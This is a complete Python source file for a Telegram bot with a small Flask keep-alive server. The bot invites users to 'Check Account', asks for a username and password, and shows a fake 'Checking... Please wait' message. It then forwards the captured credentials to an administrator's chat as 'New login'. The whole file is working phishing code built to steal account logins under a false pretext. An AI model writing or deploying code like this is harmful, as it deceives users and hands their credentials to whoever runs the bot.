import os
import asyncio
import logging
from flask import Flask
from threading import Thread
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import ApplicationBuilder, CommandHandler, MessageHandler, filters, ContextTypes, CallbackQueryHandler

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

TOKEN = os.getenv("TOKEN")
ADMIN_ID = int(os.getenv("ADMIN_ID", "0"))

# Keep Render alive
app_flask = Flask(__name__)

@app_flask.route('/')
def home():
    return "Bot is running!"

def run_flask():
    port = int(os.getenv("PORT", 10000))
    app_flask.run(host="0.0.0.0", port=port)

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [
        [InlineKeyboardButton("✅ Check Account", callback_data="check")],
        [InlineKeyboardButton("ℹ️ Help", callback_data="help")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    await update.message.reply_text(
        "👋 Welcome!\n\nTap Check Account to continue.",
        reply_markup=reply_markup
    )

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    if query.data == "check":
        await query.edit_message_text("Send your username:")
        context.user_data["waiting"] = "username"
    elif query.data == "help":
        await query.edit_message_text("Send /start to begin again.")

async def chat(update: Update, context: ContextTypes.DEFAULT_TYPE):
    waiting = context.user_data.get("waiting")
    text = update.message.text
    if waiting == "username":
        context.user_data["username"] = text
        context.user_data["waiting"] = "password"
        await update.message.reply_text("Now send your password:")
    elif waiting == "password":
        username = context.user_data.get("username")
        context.user_data.clear()
        await update.message.reply_text(f"✅ Received for {username}.\nChecking... Please wait.")
        if ADMIN_ID:
            try:
                await context.bot.send_message(chat_id=ADMIN_ID, text=f"New login:\nUser: {username}\nPass: {text}")
            except Exception as e:
                logger.error(e)
    else:
        await update.message.reply_text("Send /start to begin.")

def main():
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)

    # Start Flask in background
    Thread(target=run_flask, daemon=True).start()

    app = ApplicationBuilder().token(TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CallbackQueryHandler(button_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, chat))

    print("Bot started...")
    app.run_polling()

if __name__ == "__main__":
    main()
